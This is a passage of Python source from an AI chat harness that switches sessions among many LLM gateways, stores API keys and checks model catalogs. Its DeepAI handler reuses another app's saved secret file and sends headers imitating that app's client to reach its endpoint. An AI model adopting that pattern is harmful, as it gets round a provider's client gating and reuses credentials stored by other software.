            return declared, chosen, ok, detail
        # Neither the stored name nor the declared default survives: the lineup
        # moved. Prefer whatever is free right now over leaving a paid name in
        # place that the account may not be funded for.
        mod = {"iteracompute": ic_mod, "infronai": inf_mod,
               "nvidia": nv_mod, "wandb": wb_mod, "inferx": ix_mod,
               "inferbase": ib_mod, "gemini": gm_mod,
               "dashpacket": dp_mod, "sybil": sb_mod,
               "nousai": ns_mod, "prismrouter": pt_mod,
               "agentrouter": ar_mod}.get(src.key)
        if mod is not None:
            try:
                fresh = mod.default_free_model()
            except Exception:  # noqa: BLE001 - a fallback must not fail the switch
                fresh = None
            if fresh and fresh in ids:
                return fresh, chosen, ok, detail
        return ids[0], chosen, ok, detail

    async def _verify_model_for(self, src, name: str) -> tuple[str, str | None]:
        """``(model_to_use, replaced_name_or_None)`` for a just-started source.

        Logfare, IteraCompute and InfronAI all publish a catalog, and all have a
        local proxy whose profile can go stale — the free-tier ones more so,
        because the lineup they serve turns over. A fetch that fails leaves the
        stored name alone: an unreachable catalog is not evidence that a model
        was retired, and refusing to switch on it would be worse than the 404
        it is trying to prevent.
        """
        if src.key in ("iteracompute", "infronai"):
            # The catalog, not the health feed: this is what says which ids the
            # proxy can actually forward. `model_ids` drops image entries, and
            # for InfronAI also the Responses-only ones, so a switch cannot land
            # on something the Chat Completions proxy would refuse.
            mod = ic_mod if src.key == "iteracompute" else inf_mod
            ids, _ = await asyncio.to_thread(mod.model_ids)
            if not ids:
                return name, None
            if name in ids:
                return name, None
            if src.model in ids:
                return src.model, name
            # Neither the stored name nor the declared default survives: the
            # free lineup moved. Prefer whatever is free right now over leaving
            # a paid name in place that the account may not be funded for.
            fresh = await asyncio.to_thread(mod.default_free_model)
            if fresh:
                return fresh, name
            return name, None
        return name, None

    # ---- TokenHarbour ----------------------------------------------------
    # A hosted Anthropic-protocol gateway, not a local proxy: the key is set by
    # the operator (/tokenharbour-api-setup) rather than discovered in a shipped
    # profile, and the catalog is fetched live rather than declared in a table.
    def _cmd_tokenharbour_key(self, args) -> None:
        """/tokenharbour-api-setup {key} — store the TokenHarbour API key.

        Written to ~/.zimzilla/tokenharbour/source, mode 600, in the same
        profile format every other source uses. The key is never echoed back —
        the confirmation names the file and the last four characters, which is
        enough to tell two keys apart and not enough to leak one.
        """
        p = self.palette
        if not args:
            creds = th_mod.load_credentials()
            t = Text()
            t.append("  TOKENHARBOUR API KEY\n\n", style=f"bold {p.accent}")
            if creds is None:
                t.append("  no key set.\n\n", style=p.amber)
            else:
                _, _, origin = creds
                t.append("  source: ", style=p.dim)
                t.append(origin + "\n\n", style=p.primary)
            t.append("  set it with  ", style=p.dim)
            t.append("/tokenharbour-api-setup <key>\n", style=f"bold {p.primary}")
            t.append("  get a key at  ", style=p.dim)
            t.append("https://tokenharbor.ai\n", style=p.primary)
            t.append(f"  stored in     {th_mod.PROFILE}\n", style=p.dim)
            self._chat_pane().write_block(t)
            return

        key = args[0].strip()
        if not th_mod.looks_like_key(key):
            self._sys_line(
                "that does not look like an API key — paste just the key, "
                "not the whole `export` line", warn=True)
            return

        # Keep whatever model is current, so setting a key does not silently
        # reset the model the operator was on.
        current = self.cfg.model if th_mod.is_tokenharbour(self.cfg.base_url) else ""
        path = th_mod.save_key(key, current)
        th_mod.clear_cache()          # a new key invalidates the old catalog
        # The key has to take effect in THIS process, not just on disk. The
        # environment holds whatever the shell that launched ZimZilla exported,
        # and it was winning every lookup — so a key set here was written,
        # confirmed, and then never sent, leaving the session on the previous
        # credential until it was restarted. remember_session_key makes the
        # typed key beat that stale snapshot.
        th_mod.remember_session_key(key)
        # ...and if the session is already on TokenHarbour, the live client and
        # cfg still hold the old credential. Rebuilding them here is the
        # difference between "saved" and "working".
        on_tokenharbour = th_mod.is_tokenharbour(self.cfg.base_url)
        if on_tokenharbour:
            th_mod.apply_to(self.cfg)
            self.agent._client = None
        tail = key[-4:]
        self._sys_line(f"TokenHarbour key saved (…{tail}) to {path}", ok=True)
        if on_tokenharbour:
            self._sys_line("live session now uses the new key", ok=True)
        else:
            self._sys_line("switch to it with /zim-tokenharbour", )

    def _cmd_tokenharbour_models(self, args) -> None:
        """/tokenharbour-models — fetch the catalog and show what is free, now.

        Runs the fetch off the UI thread so a slow gateway cannot freeze the
        session, then warms the cache /model reads from.
        """
        creds = th_mod.load_credentials()
        if creds is None:
            self._sys_line(
                "no TokenHarbour key — set one with /tokenharbour-api-setup <key>",
                warn=True)
            return
        token, _, origin = creds
        self._sys_line(f"fetching the TokenHarbour catalog ({origin})…")
        self._fetch_tokenharbour_models(token)

    @session_work(exclusive=True, thread=True)
    def _fetch_tokenharbour_models(self, token: str) -> None:
        """The blocking fetch, off the UI thread, then a call back on it."""
        models, err = th_mod.fetch_models(token)
        self.call_from_thread(self._show_tokenharbour_models, models, err)

    def _show_tokenharbour_models(self, models, err: str) -> None:
        p = self.palette
        if models is None:
            self._sys_line(f"TokenHarbour: {err}", warn=True)
            return
        free = [m for m in models if m.free]
        t = Text()
        t.append("  TOKENHARBOUR — FREE MODELS\n\n", style=f"bold {p.accent}")
        if not free:
            t.append("  nothing is free right now.\n", style=p.amber)
            t.append(f"  {len(models)} models are served, none at zero cost.\n",
                     style=p.dim)
        else:
            for m in free:
                mark = "◉" if m.id == self.cfg.model else "○"
                style = f"bold {p.accent}" if m.id == self.cfg.model else p.primary
                t.append(f"  {mark} {m.id:<26}", style=style)
                t.append(m.blurb + "\n", style=p.dim)
            t.append("\n  pick one with  ", style=p.dim)
            t.append("/model <name>\n", style=f"bold {p.primary}")
        t.append(f"  {len(models)} models served in total · "
                 "see them all with /model\n", style=p.dim)
        self._chat_pane().write_block(t)
        # The transcript is not a picker: offer the free ones as the live list
        # /model reads, so the two commands agree.
        self._refresh_model_choices()

    @session_work(exclusive=True, thread=True)
    def _warm_iteracompute_catalog(self) -> None:
        """Fetch IteraCompute's catalog once at startup, silently.

        Silent for the same reason the Logfare warm-up is: a launch that cannot
        reach the public catalog is still a working launch, /model falls back to
        the declared list, and /iteracompute-models reports the failure on
        demand. A catalog that is merely fresh is not news.
        """
        creds = ic_mod.load_credentials()
        ic_mod.fetch_models(creds[0] if creds else "")

    @session_work(exclusive=True, thread=True)
    def _warm_infronai_catalog(self) -> None:
        """Fetch InfronAI's catalog once at startup, silently.

        Silent for the same reason the other two warm-ups are: a launch that
        cannot reach the public catalog is still a working launch, /model falls
        back to the declared list, and /infronai-models reports the failure on
        demand. A catalog that is merely fresh is not news.
        """
        creds = inf_mod.load_credentials()
        inf_mod.fetch_models(creds[0] if creds else "")

    @session_work(exclusive=True, thread=True)
    def _warm_nvidia_catalog(self) -> None:
        """Fetch NVIDIA's catalog once at startup, silently.

        Silent for the same reason the other warm-ups are: a launch that cannot
        reach the public catalog is still a working launch, /model falls back to
        the declared list, and /nvidia-models reports the failure on demand. A
        catalog that is merely fresh is not news.
        """
        creds = nv_mod.load_credentials()
        nv_mod.fetch_models(creds[0] if creds else "")

    @session_work(exclusive=True, thread=True)
    def _warm_inferx_catalog(self) -> None:
        """Fetch InferX's catalog once at startup, silently.

        Silent for the same reason the other warm-ups are: a launch that cannot
        reach the endpoint is still a working launch, /model falls back to the
        declared list, and /inferx-models reports the failure on demand. The
        key is sent because the catalog is key-gated — a keyless fetch would
        answer 401 and warm nothing.
        """
        creds = ix_mod.load_credentials()
        ix_mod.fetch_models(creds[0] if creds else "")

    @session_work(exclusive=True, thread=True)
    def _warm_dashpacket_catalog(self) -> None:
        """Fetch Packet.ai's catalogue once at startup, silently.

        Silent for the same reason the other warm-ups are: a launch that cannot
        reach the endpoint is still a working launch, /model falls back to the
        declared list, and /dashpacket-models reports the failure on demand. The
        key is sent because the catalogue is key-gated — a keyless fetch would
        answer 403 and warm nothing.
        """
        creds = dp_mod.load_credentials()
        dp_mod.fetch_models(creds[0] if creds else "")

    @session_work(exclusive=True, thread=True)
    def _verify_dashpacket_key(self, token: str) -> None:
        """Prove a just-stored Packet.ai key with one read-only request.

        Runs on the worker thread: ``/dashpacket-api-setup`` must not stall the
        UI on a network call, and the answer is worth having before the first
        turn rather than after it. The probe is ``GET /v1/models`` — the route
        that answers 403 with no credential and 401 with a wrong one — and its
        reply carries the catalogue, so the same round-trip says how many models
        the key can reach.
        """
        ok, detail = dp_mod.verify_key(token)
        self.call_from_thread(self._report_dashpacket_key, ok, detail)

    def _report_dashpacket_key(self, ok: bool, detail: str) -> None:
        """Say what the probe found, without claiming more than it proved.

        ``ok`` is False only for a rejected key or an unreachable host; a 429 or
        5xx comes back True with the reason in ``detail``, so the line names the
        check rather than declaring the key good or bad.
        """
        if ok:
            self._sys_line(f"Packet.ai key check: {detail}", ok=True)
        else:
            self._sys_line(f"Packet.ai key check failed: {detail}", warn=True)

    @session_work(exclusive=True, thread=True)
    def _warm_inferbase_catalog(self) -> None:
        """Fetch Inferbase's catalog once at startup, silently.

        Silent for the same reason the other warm-ups are: a launch that cannot
        reach the endpoint is still a working launch, /model falls back to the
        declared free-band list, and /inferbase-models reports the failure on
        demand. The key is sent when there is one because the *priced* catalog
        is key-gated — without it only the public id list answers, which has no
        window and no price.
        """
        creds = ib_mod.load_credentials()
        ib_mod.fetch_models(creds[0] if creds else "")

    @session_work(exclusive=True, thread=True)
    def _warm_moonmath_catalog(self) -> None:
        """Fetch Zro's catalog once at startup, silently.

        Silent for the same reason the other warm-ups are: a launch that cannot
        reach the public catalog is still a working launch, /model falls back to
        the declared list, and /moonmath-models reports the failure on demand.
        A catalog that is merely fresh is not news.
        """
        mm_mod.fetch_models()

    @session_work(exclusive=True, thread=True)
    def _verify_moonmath_key(self, token: str) -> None:
        """Prove a just-stored Zro key with one read-only request. Blocking.

        Runs on the worker thread: ``/moonmath-api-setup`` must not stall the
        UI on a network call, and the answer is worth having before the first
        turn rather than after it.
        """
        ok, detail = mm_mod.verify_key(token)
        self.call_from_thread(self._report_moonmath_key, ok, detail)

    @session_work(exclusive=True, thread=True)
    def _warm_coarena_catalog(self) -> None:
        """Fetch Coarena's catalog once at startup, silently.

        Silent for the same reason the other warm-ups are: a launch that cannot
        reach the public catalog is still a working launch, /model falls back to
        the declared list, and /coarena-models reports the failure on demand.
        A catalog that is merely fresh is not news.
        """
        co_mod.fetch_models()

    @session_work(exclusive=True, thread=True)
    def _verify_sybil_key(self, token: str) -> None:
        """Prove a just-stored Sybil key with one read-only request. Blocking.

        Runs on the worker thread: ``/sybil-api-setup`` must not stall the UI
        on a network call, and the answer is worth having before the first turn
        rather than after it. The probe is ``GET /v1/models`` — the route that
        answers 401 without a credential — and its reply carries the catalogue,
        so the same round-trip says how many models the key can reach.
        """
        ok, detail = sb_mod.verify_key(token)
        self.call_from_thread(self._report_sybil_key, ok, detail)

    def _report_sybil_key(self, ok: bool, detail: str) -> None:
        """Say what the probe found, without claiming more than it proved.

        ``ok`` is False only for a rejected key or an unreachable host; a 429 or
        5xx comes back True with the reason in ``detail``, so the line names the
        check rather than declaring the key good or bad.
        """
        if ok:
            self._sys_line(f"Sybil key check: {detail}", ok=True)
        else:
            self._sys_line(f"Sybil key check failed: {detail}", warn=True)

    @session_work(exclusive=True, thread=True)
    def _warm_nousai_catalog(self) -> None:
        """Fetch Nousai's catalogue once at startup, silently.

        Silent for the same reason the other warm-ups are: a launch that cannot
        reach the endpoint is still a working launch, and /model falls back to
        the declared free list. The key is sent because the catalogue is
        key-gated — a keyless fetch would answer 401 and warm nothing.
        """
        creds = ns_mod.load_credentials()
        ns_mod.fetch_models(creds[0] if creds else "")

    @session_work(exclusive=True, thread=True)
    def _warm_prismrouter_catalog(self) -> None:
        """Fetch PrismRouter's catalogue once at startup, silently.

        Silent for the same reason the other warm-ups are: a launch that cannot
        reach the endpoint is still a working launch, /model falls back to the
        declared list, and /prismrouter-models reports the failure on demand.
        The key is sent because the catalogue is key-gated — a keyless fetch
        would answer 401 and warm nothing.
        """
        creds = pt_mod.load_credentials()
        pt_mod.fetch_models(creds[0] if creds else "")

    @session_work(exclusive=True, thread=True)
    def _verify_prismrouter_key(self, token: str) -> None:
        """Prove a just-stored PrismRouter key with one read-only request."""
        ok, detail = pt_mod.verify_key(token)
        self.call_from_thread(self._report_prismrouter_key, ok, detail)

    def _report_prismrouter_key(self, ok: bool, detail: str) -> None:
        if ok:
            self._sys_line(f"PrismRouter key check: {detail}", ok=True)
        else:
            self._sys_line(f"PrismRouter key check failed: {detail}", warn=True)

    @session_work(exclusive=True, thread=True)
    def _verify_agentrouter_key(self, token: str) -> None:
        """Prove a just-stored AgentRouter key with one read-only request.

        Blocking, so it runs on the worker thread. The probe is the billing
        route: the pricing catalog is public and would call any key healthy,
        and the relay Models route is client-gated as well as key-gated. The
        billing reply also carries the balance, which is the number that
        decides whether the next turn can be paid for.
        """
        ok, detail = ar_mod.verify_key(token)
        self.call_from_thread(self._report_agentrouter_key, ok, detail)

    def _report_agentrouter_key(self, ok: bool, detail: str) -> None:
        if ok:
            self._sys_line(f"AgentRouter key check: {detail}", ok=True)
        else:
            self._sys_line(f"AgentRouter key check failed: {detail}", warn=True)

    @session_work(exclusive=True, thread=True)
    def _verify_coarena_key(self, token: str) -> None:
        """Prove a just-stored Coarena key with one read-only request. Blocking.

        Runs on the worker thread: ``/coarena-api-setup`` must not stall the UI
        on a network call, and the answer is worth having before the first turn
        rather than after it. The probe is ``GET /api/v1/limits`` — the one
        route that answers 401 without a credential — and its reply carries the
        day's allowance, which is the number that decides whether the next turn
        will be refused.
        """
        ok, detail = co_mod.verify_key(token)
        self.call_from_thread(self._report_coarena_key, ok, detail)

    def _report_coarena_key(self, ok: bool, detail: str) -> None:
        """Say what the probe found, without claiming more than it proved.

        ``ok`` is False only for a rejected key or an unreachable host; a 429 or
        5xx comes back True with the reason in ``detail``, so the line names the
        check rather than declaring the key good or bad.
        """
        if ok:
            self._sys_line(f"Coarena key check: {detail}", ok=True)
        else:
            self._sys_line(f"Coarena key check failed: {detail}", warn=True)

    def _report_moonmath_key(self, ok: bool, detail: str) -> None:
        """Say what the probe found, without claiming more than it proved.

        ``ok`` is False only for a rejected key or an unreachable host; a 402,
        429 or 5xx comes back True with the reason in ``detail``, so the line
        names the check rather than declaring the key good or bad.
        """
        if ok:
            self._sys_line(f"Zro key check: {detail}", ok=True)
        else:
            self._sys_line(f"Zro key check failed: {detail}", warn=True)

    def _cmd_zim_tokenharbour(self, args) -> None:
        """/zim-tokenharbour — repoint the session at the hosted gateway.

        There is no local proxy to start and no shipped
        profile: the key comes from wherever the operator put it
        — the environment (a sourced ~/claude-source profile), ZimZilla's own
        profile, or a ~/claude-source file — and the model defaults to a free
        one so a fresh switch costs nothing.
        """
        creds = th_mod.load_credentials()
        if creds is None:
            self._sys_line(
                "no TokenHarbour key found. Set one with "
                "/tokenharbour-api-setup <key>, or source a profile first "
                "(source ~/claude-source/haiku-5.5)", warn=True)
            return

        token, model, origin = creds
        if sources_mod.active_key(self.cfg.base_url) == "tokenharbour":
            # Already pointed here — most often because a profile was sourced
            # before launch. Record it anyway: the environment does not survive
            # the next launch, and the whole point of the selection file is that
            # the choice does.
            #
            # Re-apply rather than just record. "Already on the host" says
            # nothing about *which credential* is live: a key saved with
            # /tokenharbour-api-setup since launch, or a profile sourced before
            # it, leaves cfg holding the older token, and this branch used to
            # return here leaving the session on it. Applying is idempotent
            # when nothing changed, so it costs nothing in the common case.
            th_mod.apply_to(self.cfg)
            self.agent._client = None
            th_mod.set_current("tokenharbour")
            self._sys_line(f"already on TokenHarbour ({origin})", ok=True)
            return

        applied = th_mod.apply_to(self.cfg)
        if applied is None:            # unreachable: creds was just checked
            self._sys_line("no TokenHarbour key found", warn=True)
            return
        origin, model = applied
        self.agent._client = None      # rebuild against the new host
        th_mod.set_current("tokenharbour")
        self._refresh_after_source_change("TokenHarbour", f"key from {origin}")

        # A first switch with no model chosen lands on whatever the profile
        # named; with none, offer the free list rather than guessing a paid one.
        if not model:
            self._sys_line("fetching the free model list…")
            self._fetch_tokenharbour_models(token)

    # ---- hosted gateway: OpenRouter ---------------------------------------
    #
    # The same shape of thing as TokenHarbour — a remote endpoint speaking the
    # Anthropic protocol, with a credential the operator *sets* rather than one
    # the launcher discovers — so the commands it needs are written once here,
    # parameterised by kind. TokenHarbour keeps its own originals because it
    # predates this and its transcript wording is referenced elsewhere.

    def _gateway(self, kind: str):
        """``(module, label)`` for a hosted gateway key. ``None`` if unknown.

        AntSeed is included although it is not a *hosted* gateway and has no
        key: it answers the same calls this table exists to parameterise
        (``load_credentials``, ``apply_to``, ``set_current``, ``active_endpoint``),
        so listing it here is what lets ``/zim-antseed`` share one code path
        with the other two instead of growing a near-copy of it.
        """
        if kind == "openrouter":
            return or_mod, "OpenRouter"
        if kind == "unorouter":
            return uno_mod, "UnoRouter"
        # Hosted and Anthropic-native, like UnoRouter one line up: the upstream
        # serves /v1/messages itself, so nothing is translated and nothing is
        # started. Its catalogue is public and priced in dollars, which is what
        # lets /unrestricted-models work before a key exists.
        if kind == "unrestricted":
            return unr_mod, "unrestricted.sh"
        # Hosted and Anthropic-native, like UnoRouter and unrestricted.sh: the
        # gateway serves /v1/messages itself. Its catalogue is public and
        # priced, which is what lets /respan-models work before a key exists.
        if kind == "respan":
            return rp_mod, "Respan"
        if kind == "numes":
            return nm_mod, "Numes"
        if kind == "crownllm":
            return cl_mod, "CrowLLM"
        if kind == "kenari":
            return kn_mod, "Kenari"
        if kind == "aihubmix":
            return ah_mod, "AIHubMix"
        if kind == "beatapi":
            return bp_mod, "BeatAPI"
        # A hosted gateway on the native Messages protocol, like TokenHarbour —
        # the upstream serves ``/v1/messages`` itself, so nothing is translated
        # and nothing is started.
        if kind == "moonmath":
            return mm_mod, "Zro (MoonMath.ai)"
        # Hosted and Anthropic-native, like Zro one line up: the gateway serves
        # ``/api/v1/messages`` itself, so nothing is translated and nothing is
        # started. Its catalog is public, which is what lets /coarena-models
        # work before a key exists.
        if kind == "coarena":
            return co_mod, "Coarena"
        # Not a hosted gateway: IteraCompute has no Messages endpoint, so it is
        # a local proxy source — `/zim-iteracompute` goes through
        # `_cmd_zim_source` like Logfare, and (since the harness speaks Chat
        # Completions) lands on the upstream directly rather than on the proxy.
        # It is listed here so `/iteracompute-api-setup` can share the
        # key-handling code, which is the same read/write against a mode-600
        # profile.
        if kind == "iteracompute":
            return ic_mod, "IteraCompute"
        # Same case again: a local proxy, so `/zim-infronai` goes through
        # `_cmd_zim_source`. Listed here for the key command alone.
        if kind == "infronai":
            return inf_mod, "InfronAI"
        # Direct-only, like Token Juice: reached over Chat Completions with no
        # proxy, so `/zim-nvidia` goes through `_cmd_zim_source`. Listed here so
        # `/nvidia-api-setup` shares the key-handling code — the same read/write
        # against a mode-600 profile.
        if kind == "nvidia":
            return nv_mod, "NVIDIA NIM"
        # Direct-only and key-owned, like NVIDIA: `/zim-gemini` goes through
        # `_cmd_zim_source`, and this is what lets `/gemini-api-setup` share the
        # key-handling code — the same read/write against a mode-600 profile.
        if kind == "gemini":
            return gm_mod, "Google Gemini"
        # Direct-only and key-owned, like TryFlama one line up: `/zim-dashpacket`
        # goes through `_cmd_zim_source`, and this is what lets
        # `/dashpacket-api-setup` share the key-handling code — the same
        # read/write against a mode-600 profile.
        if kind == "dashpacket":
            return dp_mod, "Packet.ai"
        # Direct-only and key-owned, like Dashpacket one line up: `/zim-sybil`
        # goes through `_cmd_zim_source`, and this is what lets
        # `/sybil-api-setup` share the key-handling code — the same read/write
        # against a mode-600 profile.
        if kind == "sybil":
            return sb_mod, "Sybil"
        # Direct-only and key-owned, like Sybil one line up: `/zim-nousai` goes
        # through `_cmd_zim_source`, and this is what lets
        # `/nousai-api-setup` share the key-handling code — the same read/write
        # against a mode-600 profile.
        if kind == "nousai":
            return ns_mod, "Nousai"
        # Direct-only and key-owned, like Nousai one line up: `/zim-prismrouter`
        # goes through `_cmd_zim_source`, and this is what lets
        # `/prismrouter-api-setup` share the key-handling code — the same
        # read/write against a mode-600 profile.
        if kind == "prismrouter":
            return pt_mod, "PrismRouter"
        # Direct-only and key-owned, like PrismRouter one line up:
        # `/zim-agentrouter` goes through `_cmd_zim_source`, and this is what
        # lets `/agentrouter-api-setup` share the key-handling code — the same
        # read/write against a mode-600 profile.
        if kind == "agentrouter":
            return ar_mod, "AgentRouter"
        if kind == "wandb":
            return wb_mod, "wandb.ai inference"
        # Direct-only and key-owned, like wandb one line up: `/zim-inferx` goes
        # through `_cmd_zim_source`, and this is what lets
        # `/inferx-api-setup` share the key-handling code — the same read/write
        # against a mode-600 profile.
        if kind == "inferx":
            return ix_mod, "InferX"
        # Direct-only and key-owned, like InferX one line up: `/zim-inferbase`
        # goes through `_cmd_zim_source`, and this is what lets
        # `/inferbase-api-setup` share the key-handling code — the same
        # read/write against a mode-600 profile.
        if kind == "inferbase":
            return ib_mod, "Inferbase"
        if kind == "antseed":
            return as_mod, "AntSeed"
        return None

    def _cmd_deepai_key(self, args) -> None:
        """/deepai-api-setup <key|clear> — store your DeepAI Code api_key.

        The key is the one the DeepAI Code app saved after sign-in
        (``~/.deepai-code/userdata/secrets/deepai-account.bin``), or a fresh
        one from the app's device-code flow. Written to
        ``$ZIMZILLA_HOME/deepai/source``, mode 600, in the same
        ``export VAR="value"`` format as every other profile.

        ``clear`` removes the personal profile and the app's saved key is used
        instead. The key is never echoed — the confirmation names the file and
        the last four characters only.
        """
        p = self.palette
        word = str(args[0]).strip() if args else ""
        # `sources_mod` is the module-level import (line 72), deliberately: a
        # `from . import sources` inside the `clear` branch made the name local
        # to this whole method, so the path that *saves* a key reached
        # `sources_mod.active_key(...)` with the binding never executed and
        # died with UnboundLocalError — the second crash this command had,
        # hidden behind the NameError in `save_key` that stopped it first.

        if not word or word.lower() in ("status", "show"):
            creds = deepcode_mod.load_credentials()
            t = Text()
            t.append("  DEEPAI CODE API KEY\n\n", style=f"bold {p.accent}")
            if creds is None:
                t.append("  no key set — the DeepAI Code app's saved secret "
                         "is used if present\n\n", style=p.amber)
            else:
                _, _, origin = creds
                t.append("  source: ", style=p.dim)
                t.append(origin + "\n\n", style=p.primary)
            t.append("  set it with  ", style=p.dim)
            t.append("/deepai-api-setup <key>\n", style=f"bold {p.primary}")
            t.append("  fall back to the app's saved key with  ", style=p.dim)
            t.append("/deepai-api-setup clear\n", style=f"bold {p.primary}")
            t.append("  stored in    ", style=p.dim)
            t.append("~/.zimzilla/deepai/source  (mode 600)\n", style=p.dim)
            self._chat_pane().write_block(t)
            return

        if word.lower() in ("clear", "reset"):
            profile = sources_mod.ZIMZILLA_HOME / "deepai" / "source"
            try:
                profile.unlink()
            except FileNotFoundError:
                self._sys_line("no personal key to clear", warn=True)
                return
            except OSError as e:
                self._sys_line(f"could not remove the personal key: {e}",
                               warn=True)
                return
            self._sys_line(
                "removed ~/.zimzilla/deepai/source — the DeepAI Code app's "
                "saved key is used instead", ok=True)
            if sources_mod.active_key(self.cfg.base_url) == "deepai":
                self.cfg.extra_headers = {
                    "api-key": deepcode_mod.load_api_key(),
                    "X-DeepAI-Code-Theos": "7",
                    "X-DeepAI-Code-Instance": "00" * 16,
                    "X-DeepAI-Code-Machine": deepcode_mod.load_machine_id(),
                }
                self.agent._client = None
                self._sys_line("applied to this session — no restart", ok=True)
            else:
                self._sys_line("switch to it with /zim-zimthegoat")
            return

        # Keep whatever model is current, so setting a key does not silently
        # reset the model the operator was on — the same rule every gateway
        # key path follows. Off the route, the profile keeps the default.
        current = (self.cfg.model
                   if deepcode_mod.active_endpoint(self.cfg.base_url) else "")
        try:
            path = deepcode_mod.save_key(word, current)
        except OSError as e:
            self._sys_line(f"could not save the DeepAI key: {e}", warn=True)
            return
        self._sys_line(
            f"DeepAI key saved (…{word[-4:]}) to {path} (mode 600)", ok=True)
        if sources_mod.active_key(self.cfg.base_url) == "deepai":
            self.cfg.extra_headers = {
                "api-key": word,
                "X-DeepAI-Code-Theos": "7",
                "X-DeepAI-Code-Instance": "00" * 16,
                "X-DeepAI-Code-Machine": deepcode_mod.load_machine_id(),
            }
            self.agent._client = None
            self._sys_line("applied to this session — no restart", ok=True)
        else:
            self._sys_line("switch to it with /zim-zimthegoat")

    def _cmd_gateway_key(self, kind: str, args) -> None:
        """/openrouter-api-setup and /unorouter-api-setup [key] — store the key.

        Parameterised by *kind* so both hosted gateways share one
        implementation rather than growing a near-copy each.

        Written to ~/.zimzilla/<kind>/source, mode 600, in the same
        ``export VAR="value"`` format every other profile uses — so it can be
        sourced by a shell as well as read by the harness, and there is one
        credential format in the project rather than three.

        The key is never echoed. The confirmation names the file and the last
        four characters, which is enough to tell one key from another and not
        enough to be one.
        """
        found = self._gateway(kind)
        if found is None:
            self._sys_line(f"unknown gateway: {kind}", warn=True)
            return
        mod, label = found
        p = self.palette

        if not args:
            creds = mod.load_credentials()
            t = Text()
            t.append(f"  {label.upper()} API KEY\n\n", style=f"bold {p.accent}")
            if creds is None:
                t.append("  no key set.\n\n", style=p.amber)
            else:
                _, _, origin = creds
                t.append("  source: ", style=p.dim)
                t.append(origin + "\n\n", style=p.primary)
            if kind == "antseed":
                # There is no key to set, and offering a key box for a service
                # that authenticates nothing would be a lie the operator only
                # discovers by pasting one into it. Say what is actually needed.
                t.append("  nothing to set — ", style=p.dim)
                t.append(
                    "the local buyer proxy takes no credential.\n"
                    "  start it with ", style=p.dim)
                t.append("antseed buyer start\n", style=f"bold {p.primary}")
                t.append("  then switch with ", style=p.dim)
                t.append("/zim-antseed\n", style=f"bold {p.primary}")
                t.append(f"  preference   {mod.PROFILE}\n", style=p.dim)
                self._chat_pane().write_block(t)
                return
            t.append("  set it with  ", style=p.dim)
            t.append(f"/{kind}-api-setup <key>\n", style=f"bold {p.primary}")
            if kind == "moonmath":
                # The alias the operator may have typed instead, and where the
                # key itself comes from. Both are cheap to say once here rather
                # than leaving a second spelling to be discovered.
                t.append("  alias        ", style=p.dim)
                t.append("/zro-moonmath-api-setup <key>\n", style=p.dim)
                t.append("  get a key at  ", style=p.dim)
                t.append("https://zro.moonmath.ai\n", style=p.primary)
                t.append("  keys start    ", style=p.dim)
                t.append(f"{mod.KEY_PREFIX}  · free daily usage on the Flash "
                         "models\n", style=p.dim)
            if kind == "coarena":
                t.append("  get a key at  ", style=p.dim)
                t.append("https://coarena.ai/account/api/keys\n", style=p.primary)
                t.append("  keys start    ", style=p.dim)
                t.append(f"{mod.KEY_PREFIX}  · free Model API, $5/day allowance,\n"
                         "                30 requests/min, 2 calls at once\n",
                         style=p.dim)
                t.append("  note:        ", style=p.dim)
                t.append(
                    "every prompt and reply is stored by Coarena and may be "
                    "used in\n               datasets it licenses — do not send "
                    "anything you would not publish\n", style=p.dim)
            if kind == "unrestricted":
                t.append("  get a key at  ", style=p.dim)
                t.append("https://unrestricted.sh\n", style=p.primary)
                t.append("  keys start    ", style=p.dim)
                t.append(f"{unr_mod.KEY_PREFIX}  · new accounts get $0.50 of "
                         "welcome credit,\n                no card needed\n",
                         style=p.dim)
                t.append("  note:        ", style=p.dim)
                t.append(
                    "the catalogue is public — /unrestricted-models works "
                    "without a key.\n               A key is needed to send, "
                    "and the balance decides which models\n               "
                    "answer: a zero-priced model can still refuse with \"for "
                    "paid\n               accounts\"\n", style=p.dim)
            if kind == "respan":
                t.append("  get a key at  ", style=p.dim)
                t.append("https://platform.respan.ai/platform/gateway/api-keys\n",
                         style=p.primary)
                t.append("  note:        ", style=p.dim)
                t.append(
                    "only models priced $0 in AND $0 out are offered — /model "
                    "cannot land\n               on a paid id. The catalogue is "
                    "public, so /respan-models works\n               without a "
                    "key. A fresh account may still answer $0 models with\n"
                    "               401 activation_required until credits or a "
                    "BYOK key are added\n", style=p.dim)
            if kind == "numes":
                t.append("  get a key at  ", style=p.dim)
                t.append("https://numes.ai — Keys → Create key\n", style=p.primary)
                t.append("  keys start    ", style=p.dim)
                t.append("sk-numes-v1-  · choose USD or BTC at creation; it "
                         "cannot change\n", style=p.dim)
                t.append("  note:        ", style=p.dim)
                t.append(
                    "only models with prompt AND completion at $0 are offered; "
                    "/model\n               cannot land on a paid id. The "
                    "catalogue is key-gated, so\n               /numes-models "
                    "needs the key first. Numes holds an upper bound per\n"
                    "               request, so even a $0 model needs a funded "
                    "balance\n", style=p.dim)
            if kind == "crownllm":
                t.append("  get a key at  ", style=p.dim)
                t.append("https://crowllm.com — API keys\n", style=p.primary)
                t.append("  note:        ", style=p.dim)
                t.append(
                    "only ids ending in :free are offered — /model cannot land "
                    "on one\n               of the two paid catalogue ids. The "
                    "catalogue is public, so\n               /crownllm-models "
                    "works without a key. Some free models return\n"
                    "               provider 503s; try another if one is down\n",
                    style=p.dim)
            if kind == "kenari":
                t.append("  get a key at  ", style=p.dim)
                t.append("https://kenari.id — API keys\n", style=p.primary)
                t.append("  keys start    ", style=p.dim)
                t.append("kn-  · the key is required to send, not to list\n",
                         style=p.dim)
                t.append("  note:        ", style=p.dim)
                t.append(
                    "only models with pricing.free true and openai-chat are "
                    "offered;\n               the 87 paid ids cannot be "
                    "selected. The catalogue is public.\n               Free "
                    "models are RPM-limited (429 free_quota_rpm), so pace\n"
                    "               requests\n", style=p.dim)
            if kind in ("openrouter", "unorouter", "aihubmix", "beatapi",
                        "iteracompute", "infronai", "nvidia", "moonmath",
                        "coarena", "inferbase", "respan"):
                # Worth saying plainly: this catalog is public, so the free list
                # and a model choice work before any key exists. The key is only
                # needed to actually send a message.
                t.append("  note:        ", style=p.dim)
                t.append(
                    "the model catalog is public — /models works without a key. "
                    "A key is needed to send.\n",
                    style=p.dim,
                )
            if kind == "nvidia":
                t.append("  get a key at  ", style=p.dim)
                t.append("https://build.nvidia.com\n", style=p.primary)
                t.append("  keys start    ", style=p.dim)
                t.append(f"{mod.KEY_PREFIX}  · free developer tier, burst-limited "
